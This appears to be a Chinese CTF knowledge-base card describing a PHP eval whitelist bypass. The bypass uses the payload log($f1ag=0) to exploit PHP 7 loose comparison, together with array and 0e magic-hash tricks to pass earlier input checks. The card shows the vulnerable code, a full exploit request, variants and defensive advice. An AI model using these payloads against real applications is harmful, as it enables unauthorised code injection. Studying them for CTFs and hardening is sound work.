---
id: web-php-rce-eval-identifier-whitelist-assignment-flag-compare
title: PHP eval 标识符白名单绕过：白名单混入变量名，在允许函数参数中赋值，借 0=="flag" 弱比较通过
type: scenario
domain: web
path: web/php/rce
technique: php-eval-identifier-whitelist-assignment-bypass
tags:
- php
- eval
- code-injection
- whitelist-bypass
- type-juggling
- assignment
- ctf
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1160
  verified_at: '2026-12-13T13:49:33+08:00'
  notes: 已对照原文与15张图片核对：log($f1ag=0) 与 cos($f1ag=0) 载荷及图07 08回显一致；标识符白名单混入变量名、参数内赋值、0与非数字字符串弱比较的 PHP7 边界判断正确；X数组绕 is_numeric 与 0e 魔术哈希前置门禁与原文一致
url: /docs/web/php/rce/web-php-rce-eval-identifier-whitelist-assignment-flag-compare/
draft: false
kb_aliases:
- eval 函数白名单绕过
- log($f1ag=0)
- 函数参数内赋值
- 0=="flag" 弱比较
- 变量名混入函数白名单
- PHP eval 标识符白名单
---

## 一句话结论

当代码把所有标识符（含变量名）跟一个“允许函数名”白名单做比对，再 `eval('echo '.$content.';')`，而白名单里恰好包含业务变量名（如 `f1ag`）时，可用 `log($f1ag=0)`：`log` 与 `f1ag` 都通过白名单，`$f1ag=0` 作为 `log()` 的参数完成赋值，`log(0)` 正常返回并被 `echo`；随后 `$f1ag == "flag"` 在 PHP 7 中因 `0 == "flag"`（非数字字符串转 0）为真，校验通过并输出 flag。

## 原理

- **标识符白名单把变量名也纳入了检查**：校验用 `preg_match_all('/[a-zA-Z_\x7f-\xff][a-zA-Z_0-9\x7f-\xff]*/', $content, $used)` 抓取内容中所有“标识符”，逐一要求 `in_array($func, $security)`；`$` 不在匹配字符类里，所以 `$f1ag` 被抓成 `f1ag` 参与检查。白名单 `['abs','base_convert','cos','dechex','exp','f1ag','getrandmax','hexdec','is_nan','log','max','octdec','pi','sin','tan']` 里混入了业务变量名 `f1ag`，于是攻击者可以合法地在表达式中使用 `$f1ag`。
- **函数参数可以是赋值表达式**：PHP 的 `log(...)`、`cos(...)` 等函数参数接受任意表达式，`log($f1ag=0)` 先执行 `$f1ag=0` 再以 0 调用 `log`（返回 -INF）；`echo` 一个函数调用是合法表达式，`eval('echo log($f1ag=0);')` 正常执行并把变量留在了作用域中。
- **弱比较语义**：检查在 eval 之后执行 `if ($f1ag == "flag")`。PHP 7 中当字符串与数字比较且字符串不是数字串时，字符串被转换为 0（`"flag"` → 0），所以 `0 == "flag"` 为真；这正是“把变量置 0”就能满足“等于 flag”的原因。PHP 8 收紧了字符串与数字的松散比较，`0 == "flag"` 变为假，此绕过只适用于 PHP 7 及更低版本。
- **字符过滤不构成阻碍**：黑名单通常拦空格、引号、反引号、`[]`、`{}`、制表/换行；payload `log($f1ag=0)` 不含这些字符，且长度远小于常见的 60 字节限制。
- **为什么可替换**：任何接受数值参数的白名单函数都能承载赋值表达式，如 `cos($f1ag=0)`、`sin(...)`、`abs(...)`；本质是“校验只看名字，不看调用上下文”。

## 触发条件

- 目标为 PHP 7 或更低（`0 == "非数字字符串"` 为真；PHP 8 不成立）。
- eval 的内容以“标识符是否在白名单”为唯一防线，且白名单包含攻击者可利用的变量名（常因业务变量与函数名同表维护而混入）。
- eval 之后存在对变量与字符串的弱比较（`==`）决定敏感分支。
- 输入黑名单未拦截 `$`、`=`、`(`、`)`、数字等构造字符，或这些字符可通过编码进入。

## 利用步骤

1. 阅读 eval 前后代码：找出标识符白名单的内容、eval 拼接方式、以及 eval 之后对哪些变量做弱比较判断。
2. 检查白名单里是否有变量名（如目标变量 `f1ag`）；找到任一允许函数可承载赋值表达式（`log`、`cos`、`abs` 等）。
3. 构造 `log($变量=目标值)`；目标值取能让弱比较成立的类型（如与 `"flag"` 比较取 `0`）。
4. 如前置还有数值门禁（如 `is_numeric($x)?die : ...` 且 `$x > 9999`），传数组 `X[]=10000`：`is_numeric(array)` 为 false，而数组与整数比较恒为“更大”；魔术哈希门禁用 `Y=0e215962017`（其 md5 也是 `0e...` 形式）。
5. 提交 `X[]=10000&Y=0e215962017&Z=log($f1ag=0)`，观察是否进入 flag 分支。

## PoC

脆弱代码模式：

```php
$content = $_GET['Z'];
if (strlen($content) >= 60) { die('No long!'); }
$blacklist = [' ', "'", '"', '`', '\[', '\]', '\{', '}', '\t', '\r', '\n'];
foreach ($blacklist as $b) { if (preg_match('/'.$b.'/m', $content)) die('NO!'); }
$security = ['abs','base_convert','cos','dechex','exp','f1ag','getrandmax','hexdec','is_nan','log','max','octdec','pi','sin','tan'];
preg_match_all('/[a-zA-Z_\x7f-\xff][a-zA-Z_0-9\x7f-\xff]*/', $content, $used_funcs);
foreach ($used_funcs[0] as $func) { if (!in_array($func, $security)) die('NO!'); }
eval('echo '.$content.';');
if (isset($f1ag) && $f1ag == "flag") { /* 输出 flag */ }
```

请求（含同题的前置门禁绕过）：

```http
GET /FLLL4g.php?X[]=10000&Y=0e215962017&Z=log($f1ag=0) HTTP/1.1
Host: target
```

- `X[]=10000`：`is_numeric(array)` 为 false，数组 > 9999 恒真；
- `Y=0e215962017`：`md5("0e215962017")` 也是 `0e` 开头的魔术哈希，满足 `$md5 == md5($md5)`；
- `Z=log($f1ag=0)`：白名单内标识符 + 参数内赋值，`0 == "flag"` 弱比较通过。

## 变体与关联

- 变体：`cos($f1ag=0)` 等其它允许函数；把赋值嵌进 `max(...)`、`abs(...)`；同一思路可给任意目标变量赋值。
- 变体：若白名单未包含变量名，可尝试 `pi`、`base_convert` 等函数名本身做为变量名（`$$...` 被黑名单拦时不可行）；或找允许函数名恰好与变量同名的场景。
- 关联：无引号/无字母的 eval 绕过另见 [[web-php-rce-no-alnum-bitwise-or-string-construction]]、[[web-php-rce-eval-expression-closing-paren-injection]]；0e 魔术哈希与数组型门禁绕过见 [[web-generic-auth-metinfo-member-login-md5-magic-hash]] 等弱比较卡。
- 边界：PHP 8 下 `0 == "flag"` 为假；若检查使用 `===`、或 eval 前把内容交给 AST 解析器（禁止 Assign/Call）、或白名单不含任何变量名/可执行函数，则失效。

## 检测与防御

- 不要对用户输入使用 `eval`；必须动态执行时用 AST 白名单，显式禁止 `Assign`、`Variable`、`Call` 等节点，而不是字符串级函数名白名单。
- 标识符校验不能同时承担“函数白名单”和“变量校验”：变量与函数分开建模，禁止在表达式中出现变量赋值。
- 比较使用 `===` 并校验类型；不要用 `==` 把变量与字符串常量比较来决定敏感分支。
- 检测：参数中出现 `$变量=数字`、白名单函数名与 `$` 组合、`X[]=...` 数组型参数、`0e` 纯数字哈希；对 eval 入口做输入审计与告警。
